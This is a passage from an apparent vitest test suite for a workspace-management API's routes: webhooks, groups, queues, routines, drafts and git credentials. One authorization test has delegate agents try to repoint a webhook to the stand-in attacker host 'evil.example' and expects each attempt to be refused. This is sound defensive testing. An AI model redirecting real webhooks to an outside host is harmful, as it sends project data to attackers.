        (await app.request(`/api/project/${DEMO}/icon?v=${v}`, rawInit())).headers.get('cache-control')
      expect(await cacheFor(hash ?? '')).toBe('private, max-age=31536000, immutable')
      expect(await cacheFor('0123456789abcdef')).toBe('no-cache')
      expect(served.headers.get('cache-control')).toBe('no-cache')

      expect((await put(new TextEncoder().encode('<svg/>'))).status).toBe(400)
      expect((await put(new Uint8Array(MAX_ICON_BYTES + 1))).status).toBe(413)
      expect(new Uint8Array(await (await icon.$get({ param: { projectId: DEMO } })).arrayBuffer())).toEqual(png)

      expect((await icon.$delete({ param: { projectId: DEMO } })).status).toBe(204)
      expect((await icon.$get({ param: { projectId: DEMO } })).status).toBe(404)
    })
  })

  describe('project webhook routes', () => {
    const HOST = 'srv.tailnet.ts.net'
    const ALICE = asTailnet('alice@example.com', HOST)
    const ADMIN = asTailnet('admin@example.com', HOST)
    const MEMBER = asTailnet('member@example.com', HOST)
    const OWNED = '1a2b3c4d-5e6f-4a7b-8c9d-0e1f2a3b4c5d'

    beforeEach(() => { vi.stubEnv('YAAC_ALLOWED_HOSTS', HOST) })
    afterEach(() => { vi.unstubAllEnvs() })

    it('lets the owner set and rotate, an admin read and remove, and refuses a member and any delegate', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test', access: () => 'tailnet' }))
      const as = (headers: Record<string, string>) => ({ headers })
      const alice = await seeTailnetUser('alice@example.com', 'alice')
      await setUserRole(await seeTailnetUser('admin@example.com', 'admin'), 'admin')
      await seeTailnetUser('member@example.com', 'member')
      await recordTestProject(OWNED, { owner: alice })
      const hook = client.project[':projectId'].webhook
      const param = { projectId: OWNED }

      expect(await (await hook.$get({ param }, as(ALICE))).json()).toEqual({ webhook: null })
      const set = await (await hook.$put({ param, json: { url: 'https://example.com/hook' } }, as(ALICE))).json()
      expect(set).toEqual({
        webhook: { url: 'https://example.com/hook', createdAt: expect.any(Number) as number, lastDelivery: null },
        secret: expect.stringMatching(/^[0-9a-f]{64}$/) as string,
      })
      expect((await hook.$put({ param, json: { url: 'http://example.com/hook' } }, as(ALICE))).status).toBe(400)

      // An admin may read and remove it, but not point it elsewhere; a
      // member may do none of it, nor may the owner's own agent.
      expect(await (await hook.$get({ param }, as(ADMIN))).json()).toMatchObject({ webhook: { url: 'https://example.com/hook' } })
      expect((await hook.$put({ param, json: { rotateSecret: true } }, as(ADMIN))).status).toBe(403)
      expect((await hook.$get({ param }, as(MEMBER))).status).toBe(403)
      expect((await hook.$delete({ param }, as(MEMBER))).status).toBe(403)
      // Nor may the admin's own delegates: a token (no project) or a
      // workspace agent, since the admin role is a person's only.
      const adminId = await seeTailnetUser('admin@example.com', 'admin')
      const delegates: Delegate[] = [
        { kind: 'delegate', userId: alice, login: 'alice@example.com', projectId: OWNED, via: { kind: 'workspace', id: 'w', label: 'workspace w' }, ceiling: 'bypass' },
        { kind: 'delegate', userId: adminId, login: 'admin@example.com', via: { kind: 'token', id: 't', label: 'token t' }, ceiling: 'bypass' },
        { kind: 'delegate', userId: adminId, login: 'admin@example.com', projectId: OWNED, via: { kind: 'workspace', id: 'w', label: 'workspace w' }, ceiling: 'bypass' },
      ]
      for (const delegate of delegates) {
        const agent = delegateApp(() => Promise.resolve(delegate), { buildId: 'test' })
        for (const method of ['GET', 'PUT', 'DELETE']) {
          const res = await agent.request(`/api/project/${OWNED}/webhook`, rawInit({
            method, ...(method === 'PUT' ? { body: JSON.stringify({ url: 'https://evil.example/' }) } : {}),
          }))
          expect(res.status, `${delegate.via.label} of ${delegate.login ?? ''}: ${method}`).toBe(403)
        }
      }
      expect(await (await hook.$get({ param }, as(ALICE))).json()).toMatchObject({ webhook: { url: 'https://example.com/hook' } })

      const rotated = await (await hook.$put({ param, json: { rotateSecret: true } }, as(ALICE))).json()
      expect(rotated.secret).toMatch(/^[0-9a-f]{64}$/)
      expect(rotated.secret).not.toBe(set.secret)
      expect((await hook.$delete({ param }, as(ADMIN))).status).toBe(204)
      expect(await (await hook.$get({ param }, as(ALICE))).json()).toEqual({ webhook: null })
      expect((await hook.$delete({ param }, as(ALICE))).status).toBe(404)
    })
  })

  describe('workspace retention routes', () => {
    it('previews the backlog a retention would delete, then sets it and deletes that backlog', async () => {
      const app = buildApp({ buildId: 'test' })
      const client = makeTestApiClient(app)
      const retention = client.project[':projectId']['workspace-auto-delete']
      vi.useFakeTimers({ toFake: ['Date'] })
      try {
        vi.setSystemTime(Date.now() - 10 * 24 * 60 * 60_000)
        await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'sess-old' })
        await recordWorkspaceStopped(DEMO, 'sess-old')
      } finally {
        vi.useRealTimers()
      }
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'sess-new' })
      await recordWorkspaceStopped(DEMO, 'sess-new')

      const preview = await (await retention.$get({ param: { projectId: DEMO }, query: { days: '7' } })).json()
      expect(preview.expired).toBe(1)
      expect((await app.request(`/api/project/${DEMO}/workspace-auto-delete?days=0`)).status).toBe(400)

      const set = await retention.$put({ param: { projectId: DEMO }, json: { days: 7, before: preview.before } })
      expect(await set.json()).toEqual({ deleted: 1, kept: [] })
      expect([...(await getProjectWorkspaceRows(DEMO)).keys()]).toEqual(['sess-new'])
      const listed = await (await client.project.list.$get()).json()
      expect(listed.find((p) => p.id === DEMO)?.stoppedWorkspaceRetentionDays).toBe(7)

      expect(await (await retention.$put({ param: { projectId: DEMO }, json: { days: null } })).json()).toEqual({ deleted: 0, kept: [] })
      expect((await getProjectRow(DEMO))?.stoppedWorkspaceRetentionDays).toBeUndefined()
    })
  })

  // Sidebar groups through the routes. Changes must show on the snapshot,
  // and a stale group id must fail rather than file a workspace where
  // nothing lists it.
  describe('workspace group routes', () => {
    const client = (): ReturnType<typeof makeTestApiClient> =>
      makeTestApiClient(buildApp({ buildId: 'test' }))

    const seed = async (...workspaceIds: string[]): Promise<void> => {
      for (const workspaceId of workspaceIds) {
        await recordWorkspaceCreated({ projectId: DEMO, workspaceId })
      }
    }

    /** Create a group around `workspaceId` and hand back its new id. */
    const createGroup = async (workspaceId: string, name = 'Release'): Promise<string> => {
      const res = await client().workspace.group.create.$post({
        json: { projectId: DEMO, workspaceId, name },
      })
      expect(res.status).toBe(200)
      return (await res.json()).groupId
    }

    it('creates a group around a workspace and surfaces it for the snapshot', async () => {
      await seed('sess-a')
      const groupId = await createGroup('sess-a')

      expect(await listWorkspaceGroups(DEMO)).toEqual([expect.objectContaining({
        groupId, projectId: DEMO, name: 'Release', pinned: false,
      })])
      expect((await getProjectWorkspaceRows(DEMO)).get('sess-a')?.groupId).toBe(groupId)
    })

    it('renames, pins and deletes it, releasing its workspaces', async () => {
      await seed('sess-a')
      const groupId = await createGroup('sess-a')

      await client().workspace.group.rename.$post({ json: { projectId: DEMO, groupId, name: 'Shipping' } })
      await client().workspace.group['set-pinned'].$post({ json: { projectId: DEMO, groupId, pinned: true } })
      expect(await listWorkspaceGroups(DEMO)).toEqual([expect.objectContaining({
        name: 'Shipping', pinned: true,
      })])

      await client().workspace.group.delete.$post({ json: { projectId: DEMO, groupId } })
      expect(await listWorkspaceGroups(DEMO)).toEqual([])
      expect((await getProjectWorkspaceRows(DEMO)).get('sess-a')?.groupId).toBeUndefined()
    })

    it('moves a workspace in and out of a group, and 404s an unknown one', async () => {
      await seed('sess-a', 'sess-b')
      const groupId = await createGroup('sess-a')

      await client().workspace.group.move.$post({
        json: { projectId: DEMO, workspaceId: 'sess-b', group: groupId },
      })
      expect((await getProjectWorkspaceRows(DEMO)).get('sess-b')?.groupId).toBe(groupId)

      await client().workspace.group.move.$post({
        json: { projectId: DEMO, workspaceId: 'sess-b', group: null },
      })
      expect((await getProjectWorkspaceRows(DEMO)).get('sess-b')?.groupId).toBeUndefined()

      // A drop onto a group another client has already deleted.
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/group/move', rawInit({
        method: 'POST',
        body: JSON.stringify({ projectId: DEMO, workspaceId: 'sess-b', group: 'gone' }),
      }))
      expect(res.status).toBe(404)
    })

    // docs/workspace-groups.md
    it('sets and clears a workspace limit, refusing a move of a live workspace into a full group', async () => {
      await seed('sess-a', 'sess-b')
      const groupId = await createGroup('sess-a')
      const setLimit = (workspaceLimit: unknown): Promise<Response> => Promise.resolve(buildApp({ buildId: 'test' })
        .request('/api/workspace/group/set-limit', rawInit({
          method: 'POST', body: JSON.stringify({ projectId: DEMO, groupId, workspaceLimit }),
        })))

      // It answers the group it set, which may have been named rather than
      // given by id.
      const set = await setLimit(1)
      expect(set.status).toBe(200)
      expect(await set.json()).toEqual({ groupId, name: 'Release' })
      // A create in flight there holds the one slot.
      registerProvisioning({ workspaceId: 'creating', projectId: DEMO, tool: 'claude', kind: 'create', groupId })
      expect(await listWorkspaceGroups(DEMO)).toEqual([expect.objectContaining({ groupId, workspaceLimit: 1 })])
      for (const bad of [0, -1, 1.5, '2']) expect((await setLimit(bad)).status, String(bad)).toBe(400)

      const move = await buildApp({ buildId: 'test' }).request('/api/workspace/group/move', rawInit({
        method: 'POST', body: JSON.stringify({ projectId: DEMO, workspaceId: 'sess-b', group: groupId }),
      }))
      expect(move.status).toBe(409)
      expect(((await move.json()) as { error: { message: string } }).error.message)
        .toContain('group "Release" is at its workspace limit of 1 (running or starting)')

      expect((await setLimit(null)).status).toBe(200)
      expect((await listWorkspaceGroups(DEMO))[0]).not.toHaveProperty('workspaceLimit')
    })

    it('404s a group created around a workspace that is not there', async () => {
      // Otherwise the group has no member, so the sidebar never shows it and
      // it can't be deleted.
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/group/create', rawInit({
        method: 'POST',
        body: JSON.stringify({ projectId: DEMO, workspaceId: 'nope', name: 'Release' }),
      }))
      expect(res.status).toBe(404)
      expect(await listWorkspaceGroups(DEMO)).toEqual([])
    })

    it('rejects a group name longer than the store keeps', async () => {
      // The store truncates to MAX_TITLE_LENGTH, so two long names with the
      // same prefix would become one group.
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/group/create', rawInit({
        method: 'POST',
        body: JSON.stringify({
          projectId: DEMO,
          workspaceId: 'sess-a',
          name: 'x'.repeat(MAX_TITLE_LENGTH + 1),
        }),
      }))
      expect(res.status).toBe(400)
      expect(await listWorkspaceGroups(DEMO)).toEqual([])
    })

    it('rejects a blank group name', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/group/create', rawInit({
        method: 'POST',
        body: JSON.stringify({ projectId: DEMO, workspaceId: 'sess-a', name: '' }),
      }))
      expect(res.status).toBe(400)
    })
  })

  // Queued workspaces through the routes (docs/queued-workspaces.md). Only
  // the create a launch runs is mocked.
  describe('queued workspace routes', () => {
    const client = (): ReturnType<typeof makeTestApiClient> =>
      makeTestApiClient(buildApp({ buildId: 'test' }))
    const post = (route: string, body: unknown): Promise<Response> =>
      Promise.resolve(buildApp({ buildId: 'test' }).request(`/api/workspace/queue/${route}`, rawInit({
        method: 'POST', body: JSON.stringify(body),
      })))

    beforeEach(async () => {
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'parent', repos: [{ repoId: DEMO, path: '', baseBranch: 'main' }] })
      await insertSession(DEMO, 'parent', { cwd: '', tool: 'claude', mode: 'tui', permissionMode: 'plan' })
    })

    it('queues, edits and runs one — once', async () => {
      const { groupId } = await (await client().workspace.group.create.$post({
        json: { projectId: DEMO, name: 'review' },
      })).json()
      const queued = await (await client().workspace.queue.create.$post({
        json: { project: DEMO, parent: 'parent', prompt: 'follow up', tool: 'claude', title: 'Named', group: 'review', imageId: STOCK_IMAGE_ID },
      })).json()
      expect(queued).toMatchObject({
        parentWorkspaceId: 'parent', permissionMode: 'plan', title: 'Named', groupId, imageId: STOCK_IMAGE_ID,
        selection: { repos: [{ repo: DEMO, branch: 'main' }], nested: false },
      })

      const edited = await (await client().workspace.queue.update.$post({
        json: { id: queued.id, prompt: 'follow up, edited' },
      })).json()
      expect(edited).toMatchObject({ prompt: 'follow up, edited', title: 'Named', groupId, imageId: STOCK_IMAGE_ID })
      // A group named but not yet made is created, as a create's is.
      const refiled = await (await client().workspace.queue.update.$post({
        json: { id: queued.id, group: 'fresh group' },
      })).json()
      expect(refiled.groupId).not.toBe(groupId)
      expect(await listWorkspaceGroups(DEMO)).toContainEqual(
        expect.objectContaining({ groupId: refiled.groupId, name: 'fresh group' }))

      // A launch still in flight: a second Run now loses the claim.
      let finish!: () => void
      // Records the workspace row like the real create; the launched entry
      // has a foreign key to it.
      mockCreateWorkspace.mockImplementation((projectId, opts) => new Promise((resolve) => {
        finish = () => {
          void recordWorkspaceCreated({ projectId: projectId, workspaceId: opts.workspaceId ?? 'x' }).then(() =>
            resolve({ workspaceId: opts.workspaceId ?? 'x', jobName: 'j', forwardedPorts: [] }))
        }
      }))
      const run = await client().workspace.queue.run.$post({ json: { id: queued.id } })
      expect(run.status).toBe(200)
      const { workspaceId } = await run.json()
      expect((await post('run', { id: queued.id })).status).toBe(409)
      expect((await post('discard', { id: queued.id })).status).toBe(409)

      await vi.waitFor(() => { expect(mockCreateWorkspace).toHaveBeenCalledTimes(1) })
      expect(mockCreateWorkspace.mock.calls[0][1]).toMatchObject({
        workspaceId,
        session: expect.objectContaining({ prompt: 'follow up, edited', permissionMode: 'plan' }) as unknown,
        start: expect.objectContaining({ repos: [expect.objectContaining({ path: '', branch: 'main' })], cwd: '' }) as unknown,
        title: 'Named',
        groupId: refiled.groupId,
        imageId: STOCK_IMAGE_ID,
      })
      finish()
      // The entry became the workspace; there is nothing left to run.
      await vi.waitFor(async () => { expect(await getQueuedWorkspaceRow(queued.id)).toBeUndefined() })
      expect((await post('run', { id: queued.id })).status).toBe(404)
    })

    // docs/workspace-groups.md
    it('queues with no parent only into a group with a workspace limit', async () => {
      const { groupId } = await (await client().workspace.group.create.$post({
        json: { projectId: DEMO, name: 'workers' },
      })).json()
      await client().workspace.group.create.$post({ json: { projectId: DEMO, name: 'open' } })
      registerProvisioning({ workspaceId: 'creating', projectId: DEMO, tool: 'claude', kind: 'create', groupId })
      for (const group of [undefined, 'nowhere', 'open']) {
        const res = await post('create', { project: DEMO, prompt: 'p', ...(group !== undefined ? { group } : {}) })
        expect(res.status, String(group)).toBe(400)
      }
      expect((await client().workspace.group['set-limit'].$post({ json: { projectId: DEMO, groupId, workspaceLimit: 1 } })).status).toBe(200)

      // A branch, since the fixture project has no clone to read a default from.
      const waiting = await (await post('create', { project: DEMO, prompt: 'p', group: 'workers', branch: 'main' })).json() as { id: string }
      expect(waiting).toMatchObject({ groupId, waitingForRoom: true })
      expect(waiting).not.toHaveProperty('parentWorkspaceId')
      // Run now is refused while the group is full.
      expect((await post('run', { id: waiting.id })).status).toBe(409)
      expect(mockCreateWorkspace).not.toHaveBeenCalled()
    })

    it('refuses a cycle in a chain, and splices a discarded link\'s children up', async () => {
      const queue = async (parent: string, prompt: string): Promise<string> =>
        (await (await client().workspace.queue.create.$post({
          json: { project: DEMO, parent, prompt },
        })).json()).id
      const top = await queue('parent', 'top')
      const middle = await queue(top, 'middle')
      const bottom = await queue(middle, 'bottom')

      expect((await post('update', { id: top, parent: bottom })).status).toBe(400)
      expect((await post('discard', { id: middle })).status).toBe(204)
      expect((await getQueuedWorkspaceRow(bottom))?.parentQueuedId).toBe(top)
      expect((await post('discard', { id: middle })).status).toBe(404)
      // An entry with no prompt would launch an agent nobody is watching.
      expect((await post('create', { project: DEMO, parent: 'parent', prompt: '' })).status).toBe(400)
    })
  })

  // Scheduled starts, timeouts and routines (docs/routines.md) through the
  // routes: what each takes and refuses, and whose zone a time is read in.
  describe('schedule routes', () => {
    const post = (route: string, body: unknown): Promise<Response> =>
      Promise.resolve(buildApp({ buildId: 'test' }).request(`/api/${route}`, rawInit({
        method: 'POST', body: JSON.stringify(body),
      })))
    const json = async <T>(res: Response | Promise<Response>): Promise<T> => {
      const r = await res
      expect(r.status, await r.clone().text()).toBe(200)
      return await r.json() as T
    }

    it('reads an offset-less start time in the user\'s zone, else UTC, and takes one start only', async () => {
      const base = { project: DEMO, prompt: 'later', tool: 'claude', branch: 'main' }
      const utc = await json<{ startAt: string }>(post('workspace/queue/create', { ...base, startAt: '2099-03-04T09:30', timeout: 45 }))
      expect(utc).toMatchObject({ startAt: '2099-03-04T09:30:00.000Z', timeoutMinutes: 45 })
      await json(buildApp({ buildId: 'test' }).request('/api/config/time-zone', rawInit({
        method: 'PUT', body: JSON.stringify({ timeZone: 'Asia/Tokyo', pinned: true }),
      })))
      const tokyo = await json<{ startAt: string }>(post('workspace/queue/create', { ...base, startAt: '2099-03-04T09:30' }))
      expect(tokyo.startAt).toBe('2099-03-04T00:30:00.000Z')
      expect((await (await client().workspace.queue.list.$get({ query: {} })).json()).map((e) => e.startAt))
        .toEqual([utc.startAt, tokyo.startAt])

      expect((await post('workspace/queue/create', { ...base, startAt: '10:00', startIn: 5 })).status).toBe(400)
      expect((await post('workspace/queue/create', { ...base, parent: 'parent', startIn: 5 })).status).toBe(400)
      expect((await post('workspace/queue/create', base)).status).toBe(400)
      expect((await post('workspace/queue/create', { ...base, startAt: 'soonish' })).status).toBe(400)
      expect((await post('workspace/queue/create', { ...base, startIn: 5, timeout: 0 })).status).toBe(400)
    })

    it('creates, edits, pauses and deletes a routine, refusing a bad cron or zone', async () => {
      const base = { project: DEMO, name: 'Nightly', prompt: 'triage', tool: 'claude', branch: 'main' }
      expect((await post('routine/create', { ...base, cron: 'every night' })).status).toBe(400)
      expect((await post('routine/create', { ...base, cron: '@daily', timeZone: 'Mars/Olympus' })).status).toBe(400)
      const created = await json<{ id: string; groupId?: string; timeZone: string; nextRuns: string[] }>(
        post('routine/create', { ...base, cron: '0 9 * * 1-5', timeout: 120, imageId: STOCK_IMAGE_ID }))
      expect(created).toMatchObject({ timeZone: 'UTC', imageId: STOCK_IMAGE_ID })
      expect(created.nextRuns).toHaveLength(3)
      expect(await listWorkspaceGroups(DEMO)).toContainEqual(expect.objectContaining({ groupId: created.groupId, name: 'Nightly' }))
      const updated = await json(post('routine/update', { id: created.id, timeout: null, group: null }))
      expect(updated).not.toHaveProperty('groupId')
      expect(updated).toMatchObject({ imageId: STOCK_IMAGE_ID })
      expect(await json(post('routine/pause', { id: created.id }))).toMatchObject({ paused: true, nextRuns: [] })
      expect(await json(post('routine/resume', { id: created.id }))).toMatchObject({ paused: false })
      expect((await (await client().routine.list.$get({ query: {} })).json()).map((r) => r.id)).toEqual([created.id])
      expect(await json(buildApp({ buildId: 'test' }).request(`/api/routine/runs?id=${created.id}`))).toEqual({ runs: [] })
      expect((await post('routine/delete', { id: created.id })).status).toBe(204)
      expect((await post('routine/delete', { id: created.id })).status).toBe(404)
    })

    function client(): ReturnType<typeof makeTestApiClient> {
      return makeTestApiClient(buildApp({ buildId: 'test' }))
    }
  })

  // Drafts through the routes (docs/draft-workspaces.md): a save without an
  // id makes one, with an id replaces it, and the snapshot carries them.
  describe('draft workspace routes', () => {
    const post = (route: string, body: unknown): Promise<Response> =>
      Promise.resolve(buildApp({ buildId: 'test' }).request(`/api/workspace/draft/${route}`, rawInit({
        method: 'POST', body: JSON.stringify(body),
      })))
    const settings = { prompt: 'someday', tool: 'claude', mode: 'tui', permissionMode: 'plan' }

    it('saves, replaces and discards a draft', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const saved = await (await client.workspace.draft.save.$post({
        json: {
          project: DEMO, prompt: 'someday', tool: 'codex', mode: 'acp', permissionMode: 'plan', repos: [{ repo: 'demo', branch: 'dev' }],
          imageId: STOCK_IMAGE_ID,
        },
      })).json()
      expect(saved).toMatchObject({ projectId: DEMO, tool: 'codex', mode: 'acp', repos: [{ repo: 'demo', branch: 'dev' }], imageId: STOCK_IMAGE_ID })

      const replaced = await (await client.workspace.draft.save.$post({
        json: { id: saved.id, project: DEMO, prompt: 'someday', tool: 'claude', mode: 'tui', permissionMode: 'plan', startAfter: 'w1' },
      })).json()
      expect(replaced).toMatchObject({ id: saved.id, tool: 'claude', startAfter: 'w1' })
      expect(replaced).not.toHaveProperty('branch')
      expect(replaced).not.toHaveProperty('imageId')
      expect((await listDraftWorkspaces()).map((d) => d.id)).toEqual([saved.id])

      expect((await post('discard', { id: saved.id })).status).toBe(204)
      expect((await post('discard', { id: saved.id })).status).toBe(404)
      // A draft that is gone is not silently re-created by a save naming it.
      expect((await post('save', { id: saved.id, project: DEMO, ...settings })).status).toBe(404)
      // An empty prompt has nothing to keep.
      expect((await post('save', { project: DEMO, ...settings, prompt: '' })).status).toBe(400)
      expect((await listDraftWorkspaces())).toEqual([])
    })

    // The draft is deleted only after the create succeeds, so a failed
    // create keeps the prompt.
    it('drops the draft a create or queue names, once it has succeeded', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const draft = async (): Promise<string> => (await (await client.workspace.draft.save.$post({
        json: { project: DEMO, prompt: 'someday', tool: 'claude', mode: 'tui', permissionMode: 'plan' },
      })).json()).id
      const ids = async (): Promise<string[]> => (await listDraftWorkspaces()).map((d) => d.id)

      const failed = await draft()
      mockCreateWorkspace.mockRejectedValueOnce(new ServerError('VALIDATION', 'no github token'))
      await (await client.workspace.create.$post({ json: { project: DEMO, draftId: failed } })).text()
      expect(await ids()).toEqual([failed])

      // An untitled create keeps the draft's generated title while the
      // prompt is unchanged, as a generated title its agent's can replace.
      // While it runs, the draft is hidden and its provisioning row is
      // labelled with that title.
      await setDraftWorkspaceTitle(failed, 'someday', 'Someday')
      let finish!: () => void
      mockCreateWorkspace.mockImplementationOnce(() => new Promise((resolve) => {
        finish = () => resolve({ workspaceId: 'sess-x', jobName: 'j', forwardedPorts: [] })
      }))
      const created = client.workspace.create.$post({
        json: { project: DEMO, prompt: 'someday', draftId: failed },
      }).then((res) => res.text())
      await vi.waitFor(() => expect(mockCreateWorkspace).toHaveBeenCalledTimes(2))
      expect(await ids()).toEqual([])
      expect(listProvisioning().filter((p) => p.error === undefined)).toEqual([expect.objectContaining({ title: 'Someday' })])
      // A second run of the same draft is refused before it reserves a row.
      expect((await client.workspace.create.$post({ json: { project: DEMO, draftId: failed } })).status).toBe(409)
      expect(listProvisioning().filter((p) => p.error === undefined)).toHaveLength(1)
      finish()
      await created
      expect(await ids()).toEqual([])
      expect(mockCreateWorkspace.mock.lastCall?.[1]).toMatchObject({ generatedTitle: 'Someday' })
      expect(mockCreateWorkspace.mock.lastCall?.[1]).not.toHaveProperty('title')

      const queued = await draft()
      await setDraftWorkspaceTitle(queued, 'someday', 'Someday')
      expect((await client.workspace.queue.create.$post({
        json: { project: DEMO, parent: 'nope', prompt: 'p', draftId: queued },
      })).status).toBe(404)
      expect(await ids()).toEqual([queued])
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'parent', repos: [{ repoId: DEMO, path: '', baseBranch: 'main' }] })
      expect((await client.workspace.queue.create.$post({
        json: { project: DEMO, parent: 'parent', prompt: 'someday', draftId: queued },
      })).status).toBe(200)
      expect(await ids()).toEqual([])
      expect((await listQueuedWorkspaceRows(DEMO))[0]).toMatchObject({ generatedTitle: 'Someday' })
      expect((await listQueuedWorkspaceRows(DEMO))[0]).not.toHaveProperty('title')

      // An edited prompt leaves the draft's title behind.
      const edited = await draft()
      await setDraftWorkspaceTitle(edited, 'someday', 'Someday')
      await client.workspace.queue.create.$post({
        json: { project: DEMO, parent: 'parent', prompt: 'another day', draftId: edited },
      })
      expect((await listQueuedWorkspaceRows(DEMO))[1]).not.toHaveProperty('generatedTitle')
    })

    it('keeps a draft aimed at a workspace, and drops it once a session opened from it has', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const { id } = await (await client.workspace.draft.save.$post({
        json: { project: DEMO, prompt: 'someday', tool: 'claude', mode: 'tui', permissionMode: 'plan', inWorkspace: 'parent', sessionCwd: '' },
      })).json()
      expect((await listDraftWorkspaces())[0]).toMatchObject({ id, inWorkspace: 'parent', sessionCwd: '' })
      const open = (draftId: string): Promise<Response> => client.workspace[':id'].sessions.$post({
        param: { id: 'parent' }, json: { prompt: 'someday', draftId },
      })

      expect((await open(id)).status).toBe(404)
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'parent', repos: [{ repoId: DEMO, path: '', baseBranch: 'main' }] })
      expect((await open('gone')).status).toBe(404)
      // Recorded but not running, so the open fails and the draft stays.
      expect((await open(id)).ok).toBe(false)
      expect((await listDraftWorkspaces()).map((d) => d.id)).toEqual([id])

      vi.mocked(openSession).mockResolvedValueOnce({ id: 'sn', workspaceId: 'parent' } as Awaited<ReturnType<typeof openSession>>)
      expect((await open(id)).status).toBe(201)
      expect(await listDraftWorkspaces()).toEqual([])
    })
  })

  describe('POST /auth/clear', () => {
    it('rejects an unknown service', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/auth/clear', rawInit({
        method: 'POST',
        body: JSON.stringify({ service: 'mystery' }),
      }))
      expect(res.status).toBe(400)
    })

    it('clears claude credentials when service=claude', async () => {
      await setToolCredential(BUILT_IN_USER_ID, 'claude', { kind: 'oauth', savedAt: 'x', claudeAiOauth: SAMPLE_BUNDLE })
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.auth.clear.$post({ json: { service: 'claude' } })
      expect(res.status).toBe(204)
      expect(await getToolCredential(BUILT_IN_USER_ID, 'claude')).toBeNull()
    })
  })

  describe('POST /auth/git/credentials', () => {
    it('rejects a missing name or token', async () => {
      const app = buildApp({ buildId: 'test' })
      for (const body of [{ token: 'ghp_x' }, { name: 'gh' }, { name: 'gh', token: '' }]) {
        const res = await app.request('/api/auth/git/credentials', rawInit({
          method: 'POST', body: JSON.stringify(body),
        }))
        expect(res.status).toBe(400)
      }
    })

    it('stores a named token without pushing — no project uses it yet — and refuses a taken name', async () => {
      const synced = vi.spyOn(workspaceDriver(), 'syncCredentials').mockResolvedValue(undefined)
      try {
        const client = makeTestApiClient(buildApp({ buildId: 'test' }))
        const res = await client.auth.git.credentials.$post({ json: { name: 'gh', token: 'ghp_new' } })
        expect(res.status).toBe(200)
        const { id } = await res.json()
        expect(await listCredentialSummaries(BUILT_IN_USER_ID)).toEqual([
          { id, name: 'gh', kind: 'https', preview: '***_new', repos: [] },
        ])
        expect(synced).not.toHaveBeenCalled()

        const again = await client.auth.git.credentials.$post({ json: { name: 'gh', token: 'ghp_other' } })
        expect(again.status).toBe(409)
      } finally {
        synced.mockRestore()
      }
    })
  })

  describe('POST /auth/git/ssh-keys', () => {
    it('generates a named key, answers the public half, and leaves no private material behind', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.auth.git['ssh-keys'].$post({ json: { name: 'deploy' } })
      expect(res.status).toBe(200)
      const body = await res.json()
      expect(body).toEqual({
        id: expect.any(String) as string,
        publicKey: expect.stringMatching(/^ssh-ed25519 AAAAC3NzaC1lZDI1NTE5\S+ deploy$/) as string,
      })
      expect((await listCredentialSummaries(BUILT_IN_USER_ID))[0]).toMatchObject({ name: 'deploy', kind: 'ssh', publicKey: body.publicKey })
    })

    it('rejects a blank name', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.auth.git['ssh-keys'].$post({ json: { name: '  ' } })
      expect(res.status).toBe(400)
    })
  })

  describe('PATCH /auth/git/credentials/:id', () => {
    it('renames a credential, and 404s an unknown id', async () => {
      const { id } = await addHttpsCredential(BUILT_IN_USER_ID, { name: 'old', token: 'ghp_x' })
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.auth.git.credentials[':id'].$patch({ param: { id }, json: { name: 'new' } })
      expect(res.status).toBe(204)
      expect((await listCredentialSummaries(BUILT_IN_USER_ID)).map((c) => c.name)).toEqual(['new'])

      const missing = await client.auth.git.credentials[':id'].$patch({
        param: { id: '00000000-0000-4000-8000-000000000000' }, json: { name: 'x' },
      })
      expect(missing.status).toBe(404)
    })
  })

  describe('DELETE /auth/git/credentials/:id', () => {
    it('deletes a credential in use and takes it from the runtime at once', async () => {
      await writeProject(WEB, 'https://github.com/acme/web', 'web')
      const a = await addHttpsCredential(BUILT_IN_USER_ID, { name: 'a', token: 'ghp_a' })
      await assignRepoCredential(local, WEB, a.id)
      const synced = vi.spyOn(workspaceDriver(), 'syncCredentials').mockResolvedValue(undefined)
      try {
        const client = makeTestApiClient(buildApp({ buildId: 'test' }))
        const res = await client.auth.git.credentials[':id'].$delete({ param: { id: a.id } })
        expect(res.status).toBe(204)
        expect(await listCredentialSummaries(BUILT_IN_USER_ID)).toEqual([])
        // With nothing left, the user has no bundle at all.
        expect(synced.mock.calls.at(-1)?.[0]).toEqual({})
      } finally {
        synced.mockRestore()
      }
    })

    it('deletes, but answers RUNTIME_UNAVAILABLE when the runtime could not be told', async () => {
      // Deleting is how a leaked credential is revoked, so success must not
      // be reported while the proxy still holds it.
      const { id } = await addHttpsCredential(BUILT_IN_USER_ID, { name: 'a', token: 'ghp_a' })
      const synced = vi.spyOn(workspaceDriver(), 'syncCredentials').mockRejectedValue(new Error('apiserver down'))
      try {
        const client = makeTestApiClient(buildApp({ buildId: 'test' }))
        const res = await client.auth.git.credentials[':id'].$delete({ param: { id } })
        expect(res.status).toBe(503)
        expect(await res.text()).toMatch(/deleted, but the egress proxy could not be updated.*apiserver down/)
        expect(await listCredentialSummaries(BUILT_IN_USER_ID)).toEqual([])
      } finally {
        synced.mockRestore()
      }
    })

    it('returns 404 for an unknown id, and 400 for a malformed one', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      expect((await client.auth.git.credentials[':id'].$delete({
        param: { id: '00000000-0000-4000-8000-000000000000' },
      })).status).toBe(404)
      expect((await client.auth.git.credentials[':id'].$delete({ param: { id: 'nope' } })).status).toBe(400)
    })
  })

